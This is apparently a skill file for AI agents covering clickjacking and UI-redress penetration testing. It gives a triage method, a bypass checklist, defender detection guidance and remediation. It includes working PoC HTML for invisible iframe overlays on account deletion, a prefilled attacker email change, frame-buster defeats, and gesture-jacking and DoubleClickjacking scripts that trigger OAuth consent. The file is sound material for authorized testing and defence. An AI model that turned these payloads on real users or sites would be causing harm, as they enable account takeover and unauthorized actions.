---
name: godmode-clickjacking
description: "Clickjacking / UI-redress testing for authorized web engagements: iframe overlays, X-Frame-Options and CSP frame-ancestors detection and bypass (coverage gaps, precedence quirks, frame-buster defeats), the SameSite/third-party-cookie limits on framed sessions, drag-and-drop exfiltration, 2024 gesture-jacking (fragment focus + held keypress), 2024 DoubleClickjacking (popup decoy closes on mousedown while the opener navigates to the target; no framing), SVG-filter clickjacking (2025), password-manager extension clickjacking (2025) and CSS hotwiring in rendered user CSS (2026). Includes PoC HTML. Load when a sensitive action can be triggered by one interaction and framing/UI-redress protections may be missing or bypassable. Companion arsenal.md (PoC templates) and bypasses.md (framing-header + buster defeat tree)."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application (browser UI)"
severity: medium
difficulty: intermediate
triggers:
  - "clickjacking"
  - "ui redress"
  - "ui redressing"
  - "x-frame-options"
  - "frame-ancestors"
  - "iframe overlay"
  - "doubleclickjacking"
  - "double click hijack"
  - "svg clickjacking"
  - "extension clickjacking"
  - "doubletapjacking"
tags:
  - clickjacking
  - web
  - client-side
  - ui-redress
  - framing
mitre:
  - T1189
cwe:
  - CWE-1021
  - CWE-451
owasp:
  - "A05:2021"
  - "A02:2025"
  - "WSTG-CLNT-09"
capec:
  - CAPEC-103
  - CAPEC-587
tools:
  - burp-suite
  - clickjacking-poc-generator
  - caido
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-csrf
  - godmode-xss
  - godmode-open-redirect
  - godmode-oauth
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Clickjacking (UI redressing)"
    url: "https://portswigger.net/web-security/clickjacking"
    kind: docs
  - title: "OWASP — Clickjacking Defense Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html"
    kind: standard
  - title: "OWASP WSTG — Testing for Clickjacking (WSTG-CLNT-09)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/11-Client-side_Testing/09-Testing_for_Clickjacking"
    kind: standard
  - title: "Paulos Yibelo — DoubleClickjacking: A New Era of UI Redressing (original post)"
    url: "https://www.evil.blog/2024/12/doubleclickjacking-what.html"
    date: "2024-12"
    kind: research
  - title: "PortSwigger Research — Top 10 web hacking techniques of 2024"
    url: "https://portswigger.net/research/top-10-web-hacking-techniques-of-2024"
    date: "2025-02"
    kind: research
  - title: "Lyra Rebane — SVG clickjacking (SVG Filters - Clickjacking 2.0)"
    url: "https://lyra.horse/blog/2025/12/svg-clickjacking/"
    date: "2025-12-04"
    kind: research
  - title: "blink-dev — Intent to Ship: Disable SVG filters on plugins and cross-origin/restricted iframes"
    url: "https://groups.google.com/a/chromium.org/g/Blink-dev/c/_0VldHfyj8o"
    date: "2026-04-28"
    kind: docs
  - title: "blink-dev — PSA: Discard input events to recently moved cross-origin iframes (Chrome 121)"
    url: "https://groups.google.com/a/chromium.org/g/blink-dev/c/58JoaBbCao0"
    date: "2023-11-03"
    kind: docs
  - title: "The Hacker News — DOM-based extension clickjacking exposes password managers (Marek Toth, DEF CON 33)"
    url: "https://thehackernews.com/2025/08/dom-based-extension-clickjacking.html"
    date: "2025-08-20"
    kind: blog
  - title: "PortSwigger Research — CSS: the bomb inside your inbox (CSS hotwiring)"
    url: "https://portswigger.net/research/css-the-bomb-inside-your-inbox"
    date: "2026-08-06"
    kind: research
  - title: "PortSwigger — SameSite cookies"
    url: "https://portswigger.net/web-security/csrf/samesite-cookies"
    kind: docs
  - title: "The Hacker News — New 'DoubleClickjacking' exploit bypasses clickjacking protections"
    url: "https://thehackernews.com/2025/01/new-doubleclickjacking-exploit-bypasses.html"
    date: "2025-01"
    kind: research
  - title: "Bitdefender — Emerging 'DoubleClickjacking' threat exploits double-clicks for account hijacking"
    url: "https://www.bitdefender.com/en-us/blog/hotforsecurity/emerging-doubleclickjacking-threat-exploits-double-clicks-for-account-hijacking"
    date: "2025-01"
    kind: blog
  - title: "MDN — Clickjacking"
    url: "https://developer.mozilla.org/en-US/docs/Glossary/Clickjacking"
    kind: docs
  - title: "MDN — CSP: frame-ancestors"
    url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/frame-ancestors"
    kind: docs
  - title: "textslashplain (Eric Lawrence) — Attacker Techniques: Gesture-Jacking"
    url: "https://textslashplain.com/2024/03/27/attacker-techniques-gesture-jacking/"
    date: "2024-03"
    kind: research
  - title: "The Register — Clickjacking heir 'gesture-jacking' / cross-window forgery"
    url: "https://www.theregister.com/2024/04/03/clickjacking_heir_gesture_jacking/"
    date: "2024-04"
    kind: blog
---

# Clickjacking (UI Redressing) — Offensive Testing Methodology

Clickjacking tricks a victim into clicking something other than what they perceive: the target site is framed (or windowed) and a decoy UI is overlaid so a real, authenticated click lands on a sensitive control — "delete account," "authorize app," "transfer funds," "make public." It's medium severity on its own, but on sensitive one-click actions (OAuth "Allow," 2FA disable, email change) it's effectively a UI-driven CSRF that survives anti-CSRF tokens, because the framed page issues the request itself. It does **not** automatically survive SameSite: a cross-site iframe load is a subresource request, so `SameSite=Lax` and `Strict` session cookies are not sent and the framed page renders logged out (see Detection & Triage). The 2024 **DoubleClickjacking** technique revived the class by using a real top-level page instead of a frame, which also brings `Lax` cookies back into play.

> **Authorization:** PoCs trigger real actions in the victim's authenticated session. Host PoCs only on infrastructure you control, test only against your own accounts within scope, and never deliver a PoC to a real user. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find sensitive one-interaction actions:** account deletion, email/password change, 2FA disable, OAuth consent "Allow," privacy toggle, money transfer, role grant — anything completed by a single click (or two) after the user is already logged in.
2. **Check framing defenses** on each such page: `X-Frame-Options` and CSP `frame-ancestors`. Missing/misconfigured → classic clickjacking.
3. **If framing is blocked**, evaluate bypasses (header gaps on sub-paths, precedence/typos, frame-buster defeats) and the **DoubleClickjacking** path (which doesn't need to frame the page at all).
4. **Build a PoC** (iframe overlay, or the double-click window dance) that aligns the decoy over the real control.
5. **Confirm the action fires** in a logged-in test session; capture the result.
6. **Report** with the specific missing header and a secure config.

---

## Reconnaissance & Surface Mapping

```bash
# Inspect framing headers on the sensitive page (and its sub-paths — coverage is often uneven):
curl -sD - -o /dev/null https://target.example/account/delete | \
  grep -iE 'x-frame-options|content-security-policy'

# What you want to see is their ABSENCE or a weak value:
#   X-Frame-Options: DENY|SAMEORIGIN            -> framing blocked (for XFO-respecting browsers)
#   Content-Security-Policy: frame-ancestors 'none'|'self'|https://trusted  -> framing blocked
#   (neither present) -> framable -> classic clickjacking candidate
```

Map which sensitive routes carry the headers and which don't — error pages, legacy paths, API-rendered views, and `*.target.example` subdomains frequently omit them.

---

## Detection & Triage

```text
For each sensitive one-click action page:
├─ No X-Frame-Options AND no frame-ancestors        -> FRAMABLE: classic clickjacking. Build overlay PoC.
├─ X-Frame-Options only (no CSP)                     -> blocked in XFO-respecting browsers; but XFO is
│                                                       inconsistently implemented & has no ALLOW-FROM in
│                                                       modern browsers -> test actual target browsers; CSP is the real control.
├─ frame-ancestors 'self'/'none'/allowlist          -> framing blocked by modern browsers; consider
│                                                       DoubleClickjacking (no framing required).
├─ Headers present on the PAGE but missing on a
│   sub-resource / sibling route that also acts      -> frame the unprotected route.
└─ Relies on JS frame-busting only                   -> defeat the buster (sandbox, 204, etc.).
```

**Cookie check (decides whether a framed session is logged in):**

```text
Session cookie SameSite=None; Secure  -> sent to a cross-site iframe in Chrome/Edge. Firefox (Total Cookie
                                         Protection) partitions and Safari (ITP) blocks third-party cookies by
                                         default, so the frame is usually logged out there.
SameSite=Lax or Strict                -> NOT sent to a cross-site iframe: classic framing only shows the
                                         logged-out page. Still in play: actions that need no session (signup,
                                         pre-auth forms), framing from a same-site origin (XSS or takeover on a
                                         sibling subdomain), and top-level techniques (DoubleClickjacking,
                                         gesture-jacking), where Lax cookies are sent on the GET navigation.
Attributeless cookie                  -> Chrome treats it as Lax (not sent to the frame); Firefox/Safari treat it
                                         as None, subject to their third-party cookie protections.
```

Record the browser and version with every PoC: Chrome 121+ also drops clicks on a cross-origin iframe that moved recently (blink-dev PSA, 2023-11-03), and SVG-filter tricks depend on the engine (below).

Quick framability test — drop the target in an iframe locally and see if it renders:

```html
<iframe src="https://target.example/account/delete" width="1000" height="700"></iframe>
<!-- If the frame loads the real page, it's framable. If blank/refused, headers are enforced. -->
```

---

## Exploitation

### Classic overlay clickjacking

Frame the target, lower its opacity, and float a decoy that lures the click to sit exactly over the sensitive button.

```html
<!DOCTYPE html>
<style>
  #target { position:absolute; top:0; left:0; width:1000px; height:700px;
            opacity:0.0001; z-index:2; }            /* invisible but clickable */
  #decoy  { position:absolute; z-index:1;
            /* position the lure under where the real button will be */ }
</style>
<div id="decoy">
  <h1>You won! Click "Claim prize"</h1>
  <button style="position:absolute; top:330px; left:430px;">Claim prize</button>
</div>
<iframe id="target" src="https://target.example/account/delete"></iframe>
<script>
  // Tune top/left of #target so the real "Confirm delete" button lands under the decoy button.
</script>
```

Burp generates these: select the request → **Clickbandit** (Burp's clickjacking PoC tool) to visually align the overlay.

### Prefilled-form / parameter clickjacking

If the sensitive action takes parameters via GET, prefill them so a single framed click submits attacker-chosen values (e.g. change email to `attacker@evil.test`):

```html
<iframe src="https://target.example/account/email?email=attacker@evil.test"></iframe>
<!-- overlay a decoy over the "Update" button; one click commits the attacker's email -->
```

### Frame-buster defeats (JS-only protection)

If the page only uses JavaScript frame-busting (`if (top != self) top.location = self.location`), defeat it:

```html
<!-- sandbox without allow-top-navigation blocks the buster's attempt to navigate top -->
<iframe src="https://target.example/..." sandbox="allow-forms allow-scripts"></iframe>
<!-- (note: omitting allow-same-origin may break the app; tune to what the action needs) -->

<!-- Alternative: onbeforeunload / 204 trick to cancel the buster's navigation -->
```

Modern frame-busting with `frame-ancestors` can't be defeated this way — use DoubleClickjacking instead.

### Gesture-jacking / Cross-Window Forgery (2024) — the precursor to DoubleClickjacking

Yibelo's earlier technique (also documented by Eric Lawrence) exploits a browser behavior: when a URL has a fragment `#id`, the browser **focuses the first element whose `id` matches**, so keyboard input is directed to it. The attacker lures the victim to **hold Enter or Space** on an innocuous decoy (e.g. "hold the key to prove you're human"); the attacker then opens the sensitive target in a popup navigated to `#confirmButtonId`, so the still-active keypress activates that focused button.

```html
<!-- Gesture-jacking — conceptual PoC. Authorized testing only. -->
<h1>Hold the SPACE key to verify you are human...</h1>
<script>
addEventListener('keydown', e => {
  if (e.key === ' ' || e.key === 'Enter') {
    // Open the sensitive action with a fragment that focuses its confirm button by id.
    window.open('https://target.example/oauth/authorize?client_id=ATTACKER&...#allow-button', '_blank');
    // The victim's held keypress lands on the now-focused "#allow-button".
  }
});
</script>
```

Why it works and how to kill it: the fragment-focus behavior is intended and browser vendors have no plans to change it, so the defense is app-side — **remove `id` attributes from critical buttons or randomize them per page load**, require a deliberate click (not keyboard activation) for sensitive confirms, and use `frame-ancestors`. Reported against sites like Coinbase and Yahoo for a logged-in victim. This is the conceptual parent of DoubleClickjacking.

### DoubleClickjacking (2024) — defeats X-Frame-Options and frame-ancestors

Paulos Yibelo's technique (evil.blog, December 2024; #6 in PortSwigger's Top 10 of 2024) relies on the fact that the two clicks of a double-click do not have to land in the same browsing context, and the target is never framed:

1. The attacker page (the future **opener**) opens a new top-level window on the attacker's origin. That popup shows the decoy ("double-click here"), positioned where the target's sensitive button will be.
2. After a short delay the popup sets `window.opener.location` to the sensitive URL (e.g. an OAuth consent page), so the **original tab underneath** navigates to the target.
3. The decoy closes its own window on `mousedown`. The rest of the double-click lands on the opener tab, which now shows the real button at that spot.

```html
<!-- DoubleClickjacking — flow from Yibelo's published PoC. Authorized testing only. -->
<!-- opener.html (attacker origin): the tab that will end up on the target page -->
<button onclick="go()">Start</button>
<script>
function go() {
  const w = window.open('', '_blank', 'width=1000,height=700');   // decoy popup, same position as the tab
  w.document.write(`
    <div id="d" style="position:absolute;top:330px;left:430px;width:160px;height:40px">Double-click here</div>
    <script>
      setTimeout(() => { opener.location = 'https://target.example/oauth/authorize?client_id=TEST_CLIENT&...'; }, 1000);
      document.getElementById('d').addEventListener('mousedown', () => window.close());
    <\/script>`);
}
</script>
<!-- Align top/left with the real "Allow" button on the target page; test on your own OAuth client. -->
```

What it does and does not bypass:
- **Not framed** → `X-Frame-Options` and `frame-ancestors` are irrelevant.
- **Real top-level page + real user click** → anti-CSRF tokens are present in the page, and `Lax` cookies are sent on the GET navigation that loads it. A session cookie that is only `SameSite=Strict` is withheld on that cross-site navigation, so the page may render logged out; check the target's cookie set.
- Published scope: account takeover demos on Salesforce and Slack, browser-extension and crypto-wallet prompts, and a mobile variant ("doubletapjacking"). Sites that already kept buttons disabled until a real interaction (the post names Dropbox, Stripe, LinkedIn, Coinbase and GitHub) were the counter-example.
- Yibelo's published fix keeps `form button` / submit inputs disabled until a `mousemove` or `Tab` keydown, only on hover-capable devices. The `Double-Click-Protection: strict` header in the post is a proposal, not a shipped header.

Treat this as the go-to when `frame-ancestors`/`X-Frame-Options` block classic framing but the target has a sensitive **one-click** confirmation (OAuth "Allow," "Confirm," "Authorize," wallet "Sign").

### SVG filter clickjacking (2025)

When the target is framable, SVG filters applied to the cross-origin iframe can process its pixels inside the filter graph (Lyra Rebane, 2025-12-04): `feTile` isolates one pixel and tiles it, `feBlend` difference compares it with a reference colour, `feComposite` arithmetic thresholds it, and combinations act as logic gates. The result drives a fake, responsive UI over the real frame (hover states, fake dialogs, a distorted fake CAPTCHA that makes the victim type into the real page). She demonstrated a multi-step attack on Google Docs (Google VRP, $3,133.70). Pixel values cannot be read out of a filter; data only leaves through the victim's own actions. Engine support matters: the demos work in Chrome and Firefox, `feTile` breaks in Safari, WebKit already disables SVG filters on cross-origin iframes, and Chrome has an intent to ship the same restriction (posted 2026-04-28, target moved to M150). Report it as an escalation of a framing gap; the header fix is the remediation.

### Extension UI clickjacking (password manager autofill, 2025)

Marek Tóth (DEF CON 33, August 2025) showed that the autofill UI that password manager extensions inject into the page DOM can be made invisible (opacity 0) while staying clickable, under a fake cookie banner or login pop-up. One click fills cards, personal data, credentials and in many cases TOTP codes into hidden fields that the page reads. All 11 managers tested were affected in their default settings at the time, and all of them filled credentials on every subdomain of a site, so XSS on any subdomain of a target is enough to steal the stored login for the main domain. Use it to raise the impact of subdomain XSS in a report (`godmode-xss`), and test it directly only when a password manager vendor is in scope, with a dummy vault.

### In-page UI redress via injected CSS (no framing)

Where an app renders user-supplied HTML or CSS (webmail, rich text, profile themes), a full-screen `:before`/`:after` pseudo-element inherits the click handler of the element it belongs to, so a click anywhere on the message fires a hidden UI action ("CSS hotwiring", Gareth Heyes, PortSwigger Research 2026-08-06; two Fastmail bugs fixed). An allowed `<label for="...">` can also click controls outside the user content (Outlook). Framing headers do not help. Test whether `position: fixed`, `inset`, pseudo-element `content` and `label for` survive the sanitizer; the CSS exfiltration side of the same research is in `godmode-xss`.

### Drag-and-drop exfiltration / text-field injection

Clickjacking generalizes to other gestures. With a framed (opacity-reduced) target, lure the victim to **drag** a token from the framed page into an attacker-controlled drop zone, or to type into a hidden field (keystroke redirection). Useful where a sensitive value is visible/selectable in the framed app. Historically tied to cross-site data access; feasibility depends on current browser drag-and-drop restrictions — verify on the target browser.

### XSSI / cross-site script inclusion overlap

Where a sensitive endpoint returns data as executable JS/JSONP, including it cross-site can leak it without framing — a separate class, but often found alongside weak framing posture. Triage with `godmode-cors`/`godmode-xss`.

---

## Payload Arsenal

Curated PoC templates covering the framing and no-framing paths. The **full set** — opacity/overlay scaffolds with precise alignment, nested-iframe and sandbox frame-buster defeats, the complete DoubleClickjacking and gesture-jacking scaffolds, drag-and-drop exfil, and per-action prefill templates — is in [`arsenal.md`](arsenal.md). Fire only at test accounts you own, hosted on your own origin.

```html
<!-- 1. Classic opacity overlay: invisible target on top, decoy lure underneath -->
<style>#t{position:absolute;top:0;left:0;width:1000px;height:700px;opacity:.0001;z-index:2}
#d{position:absolute;z-index:1}</style>
<div id="d"><button style="position:absolute;top:330px;left:430px">Claim prize</button></div>
<iframe id="t" src="https://target.example/account/delete"></iframe>

<!-- 2. Prefilled-parameter clickjacking (GET-driven sensitive action) -->
<iframe src="https://target.example/account/email?email=attacker@evil.test"></iframe>

<!-- 3. Frame-buster defeat (JS-only busting): sandbox without allow-top-navigation -->
<iframe src="https://target.example/..." sandbox="allow-forms allow-scripts"></iframe>
```

```html
<!-- 4. DoubleClickjacking (no framing; defeats XFO / frame-ancestors). Decoy lives in the popup,
        the opener tab is navigated to the target, the popup closes on mousedown. Full flow above. -->
<script>
const w = window.open('', '_blank', 'width=1000,height=700');
w.document.write(`<div id=d style="position:absolute;top:330px;left:430px">Double-click here</div><script>
setTimeout(()=>{opener.location='https://target.example/oauth/authorize?client_id=TEST_CLIENT&...'},1000);
d.onmousedown=()=>window.close();<\/script>`);
</script>

<!-- 5. Gesture-jacking (held keypress + #fragment focus; no framing) -->
<script>addEventListener('keydown', e => { if(e.key===' '||e.key==='Enter')
  window.open('https://target.example/oauth/authorize?...#allow-button','_blank'); });</script>
```

---

## Current Techniques & Recent CVEs

Keep this table dated and sourced; refresh on every `last_verified` bump.

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| 2024-12 | **DoubleClickjacking** — decoy popup sets `window.opener.location` to the sensitive page and closes on mousedown; the rest of the double-click lands on the opener; no framing, so X-Frame-Options and frame-ancestors do not apply | Sensitive one-click actions (OAuth consent, extension and wallet prompts, settings); mobile "doubletapjacking" | Yibelo, evil.blog (Dec 2024); PortSwigger Top 10 of 2024 #6; fix: keep buttons disabled until mousemove/Tab |
| 2023-11 | **Chrome input discard on recently moved cross-origin iframes** (Chrome 121) | Overlays that move the iframe under the cursor | blink-dev PSA 2023-11-03: clicks to a recently moved cross-origin frame are dropped |
| 2025-08 | **DOM-based extension clickjacking** — invisible but clickable password manager autofill UI under a fake banner | 11 password manager extensions tested; credentials fill on any subdomain | Marek Tóth, DEF CON 33; The Hacker News 2025-08-20 (vendor fix status varied) |
| 2025-12 | **SVG filter clickjacking** — `feTile`/`feBlend`/`feComposite` logic over cross-origin iframe pixels drives a fake interactive UI | Framable targets; Chrome and Firefox (Safari breaks `feTile`) | Lyra Rebane, lyra.horse 2025-12-04; Google Docs demo, VRP $3,133.70 |
| 2026-04 | **Chrome intent: no SVG filters on cross-origin/restricted iframes and plugins** | Limits SVG filter clickjacking in Chrome | blink-dev intent 2026-04-28, target moved to M150 (2026-05-16); WebKit already restricts; Gecko "under consideration" |
| 2026-08 | **CSS hotwiring** — full-screen pseudo-elements inherit a hidden control's click handler; `label for` clicks controls outside user content | Apps rendering user HTML/CSS; no framing | Gareth Heyes, PortSwigger Research 2026-08-06 (Fastmail fixed; Outlook label issue not fixed per article) |
| 2026-08 | **CVE-2026-74978** — Firefox "Clickjacking issue in the Widget component" | Firefox < 154, ESR < 153.1, Thunderbird | cvelistV5 record (Mozilla bug 2036097, reported as file-input clickjacking); Mozilla advisories MFSA 2026-74 and later |
| ongoing | **Header coverage gaps** — framing headers present on main page but missing on sub-paths/legacy/API views/subdomains | Inconsistent header deployment | OWASP / PortSwigger |
| ongoing | **XFO inconsistency** — `ALLOW-FROM` is obsolete, XFO unevenly implemented; `frame-ancestors` is the authoritative control (and overrides XFO where both set) | Older/edge browsers | MDN frame-ancestors; OWASP cheat sheet |
| ongoing | **Frame-buster defeats** — `sandbox` without `allow-top-navigation`, onbeforeunload/204 cancels | JS-only frame-busting | PortSwigger clickjacking |
| 2024-03 | **Gesture-jacking / Cross-Window Forgery** — `#id` fragment focuses a button; a held Enter/Space on the decoy activates it in a popped target window; no framing, and `Lax` cookies are sent on the top-level navigation | Sites with id'd sensitive buttons (reported: Coinbase, Yahoo) | Yibelo; Eric Lawrence (textslashplain); The Register. Fix: remove/randomize button `id`, require click not keypress |
| ongoing | **Browser/vendor stance** — fragment focus and rapid window switching are intended behaviour; no DoubleClickjacking header has shipped (`Double-Click-Protection: strict` was a proposal in the original post). Browsers have shipped related UI-redress limits: moved-iframe input discard (Chrome 121) and SVG filter restrictions on cross-origin frames (WebKit; Chrome intent) | All major browsers | Yibelo post; blink-dev threads above; mitigation for double-click remains app-side |

Don't invent CVE numbers; cite the vendor advisory for any product-specific clickjacking CVE. Gesture-jacking and DoubleClickjacking are recent and browser-behavior-dependent — confirm current browser behavior and cite the original disclosure.

---

## Bypass Playbook

The **full framing-defense bypass tree** — every XFO/CSP gap and precedence quirk, the complete frame-buster defeat catalogue, and the no-framing escalation path (gesture-jacking → DoubleClickjacking) with the exact control each defeats — is in [`bypasses.md`](bypasses.md).

```text
# Framing-header bypass checklist:
- Is the header on EVERY sensitive route? (test /account/delete, /settings, API-rendered confirmations,
  legacy paths, and sibling SUBDOMAINS — coverage is frequently uneven)
- XFO only, no CSP? -> some browsers/edge cases still frame; frame-ancestors is the real control
- frame-ancestors typo'd (frame-ancestor, missing directive) or set to a broad allowlist you can satisfy
- Report-Only CSP (Content-Security-Policy-Report-Only) does NOT enforce -> still framable
- frame-ancestors present but action reachable via a DIFFERENT endpoint without it
- XFO ALLOW-FROM relied on (obsolete, ignored by modern browsers) -> effectively no protection
# When framing is genuinely blocked everywhere (no-framing escalation):
- gesture-jacking: held Enter/Space + #id fragment focus on a popped target window
- DoubleClickjacking: decoy popup + opener navigated to the target + popup closes on mousedown
# Headers solid, but the app renders user HTML/CSS:
- CSS hotwiring / label-for UI redress inside the page (no framing at all)
```

---

## Proving Impact (Safe PoC)

- Use a **logged-in test account you own** and a **benign, reversible** sensitive action (toggle a profile setting, change the test account's email to another address you control, authorize a test OAuth app you registered), then revert.
- Capture: the PoC HTML (hosted on your own origin), a screen recording of the decoy → real action, and the **resulting server-side change** (setting toggled / app authorized), with timestamps.
- For DoubleClickjacking, record the double-click and the authorized-consent result on your own test OAuth client.
- Never host the PoC on target infrastructure and never run it against a real user's session.

## Detection / Defender View

- **In logs/telemetry:** sensitive actions whose referrer is an external origin (classic framing leaves a cross-origin referrer on sub-requests); OAuth authorizations / setting changes completed with abnormal timing right after a window-open from an external site (DoubleClickjacking signature); the same action triggered via an endpoint that lacks framing headers.
- **Signatures/queries:** monitor for sensitive routes served **without** `X-Frame-Options`/`frame-ancestors`; alert on `Content-Security-Policy-Report-Only` being relied on for anti-framing; flag OAuth consents with no interstitial confirmation.
- **Hunt:** header-coverage audits across all routes/subdomains; pages that rely on JS frame-busting; one-click sensitive actions with no gesture verification or re-authentication.

## Remediation

- **Set CSP `frame-ancestors`** on **every** response that can perform or confirm a sensitive action: `Content-Security-Policy: frame-ancestors 'none'` (or `'self'`/explicit allowlist). This is the authoritative, modern anti-framing control and overrides `X-Frame-Options` where both are present.
- **Also send `X-Frame-Options: DENY` (or `SAMEORIGIN`)** for legacy-browser coverage; do not use the obsolete `ALLOW-FROM`.
- **Ensure consistent coverage** — apply the headers globally (gateway/middleware), including API-rendered confirmations, error pages, legacy routes, and all subdomains; don't rely on `Report-Only`.
- **Defend against DoubleClickjacking (client-side):** disable sensitive buttons until a trusted user gesture is observed (real `mousemove`/`keydown` on the page), require a deliberate second step or re-authentication for high-impact actions, and avoid single-/double-click-only confirmation for OAuth consent and wallet signing. Add interstitial confirmation pages for consent flows.
- **Harden cookies** (`SameSite=Lax`/`Strict`) as defence-in-depth: it stops framed sessions from being logged in cross-site, but not top-level techniques such as DoubleClickjacking.
- **Widgets that must stay framable** (payment, consent, social buttons) can use IntersectionObserver v2 `trackVisibility` to refuse clicks while obscured (Chromium-only API).
- **Do not let user-supplied CSS position content over the page** (`position: fixed/absolute`, `inset`, large pseudo-elements) or use `label for` that targets controls outside the user content; render untrusted HTML in a sandboxed iframe.
- **Avoid GET-triggered state changes** and prefill-by-URL sensitive actions.

## Engagement Cheatsheet

```text
# 1. List sensitive one-click actions (delete, email/pw change, 2FA off, OAuth Allow, transfer).
# 2. curl the headers: X-Frame-Options / CSP frame-ancestors present & correct on EVERY such route?
# 3. Missing/weak? -> iframe overlay PoC (Burp Clickbandit); prefill params if GET-driven.
# 4. frame-ancestors enforced everywhere? -> DoubleClickjacking for one-click actions (no framing).
# 5. JS-only frame-buster? -> sandbox / 204 / onbeforeunload defeat.
# 6. Fire against YOUR test account, capture the server-side change, revert; report frame-ancestors fix.
```

## Pitfalls & OPSEC

- **`frame-ancestors` overrides `X-Frame-Options`** in modern browsers — judge the real protection by the CSP, and test the actual browsers your target's users have.
- **`Content-Security-Policy-Report-Only` does not block framing** — a site relying on it is still vulnerable.
- **Classic clickjacking is often triaged low** unless you prove a high-impact action; lead with the concrete action (OAuth ATO, 2FA disable).
- **DoubleClickjacking needs a sensitive one-click action and user double-click** — it won't help against multi-step confirmations with gesture checks; and it's a newer technique, so confirm current browser behaviour and cite the disclosure.
- **Don't run PoCs against real users** or host them on the target — that's an actual attack, not a test.
- **Verify the action actually fired** (server-side change), not just that the overlay aligned.
- **A cursor-following overlay that moves a cross-origin iframe** is defeated by Chrome's input discard on recently moved iframes; keep the frame still at click time and move the decoy instead.
- **Framed page logged out?** Check SameSite and third-party cookie blocking before calling it "not vulnerable" or "vulnerable": the same page may be exploitable only in Chrome with `SameSite=None` cookies.
- **Extension clickjacking:** use a dummy vault with fake cards and logins, never a real user's password manager.

## Key References

- CWE-1021 (improper restriction of rendered UI layers / UI redress), CWE-451 (UI misrepresentation of critical info); OWASP A05:2021 / A02:2025 Security Misconfiguration; WSTG-CLNT-09; CAPEC-103 (clickjacking), CAPEC-587; ATT&CK T1189.
- PortSwigger Web Security Academy — Clickjacking (UI redressing) — https://portswigger.net/web-security/clickjacking
- OWASP — Clickjacking Defense Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html
- OWASP WSTG — Testing for Clickjacking — https://owasp.org/www-project-web-security-testing-guide/
- Paulos Yibelo — DoubleClickjacking: A New Era of UI Redressing (Dec 2024) — https://www.evil.blog/2024/12/doubleclickjacking-what.html
- PortSwigger Research — Top 10 web hacking techniques of 2024 — https://portswigger.net/research/top-10-web-hacking-techniques-of-2024
- Lyra Rebane — SVG clickjacking (2025-12-04) — https://lyra.horse/blog/2025/12/svg-clickjacking/
- blink-dev — Intent to Ship: Disable SVG filters on cross-origin/restricted iframes (2026-04-28) — https://groups.google.com/a/chromium.org/g/Blink-dev/c/_0VldHfyj8o
- blink-dev — PSA: Discard input events to recently moved cross-origin iframes (2023-11-03) — https://groups.google.com/a/chromium.org/g/blink-dev/c/58JoaBbCao0
- The Hacker News — DOM-based extension clickjacking (2025-08-20) — https://thehackernews.com/2025/08/dom-based-extension-clickjacking.html
- PortSwigger Research — CSS: the bomb inside your inbox (2026-08-06) — https://portswigger.net/research/css-the-bomb-inside-your-inbox
- PortSwigger — SameSite cookies — https://portswigger.net/web-security/csrf/samesite-cookies
- The Hacker News — New "DoubleClickjacking" exploit bypasses clickjacking protections (2025) — https://thehackernews.com/2025/01/new-doubleclickjacking-exploit-bypasses.html
- Bitdefender — Emerging "DoubleClickjacking" threat (2025) — https://www.bitdefender.com/en-us/blog/hotforsecurity/emerging-doubleclickjacking-threat-exploits-double-clicks-for-account-hijacking
- MDN — Clickjacking, and CSP frame-ancestors — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/frame-ancestors
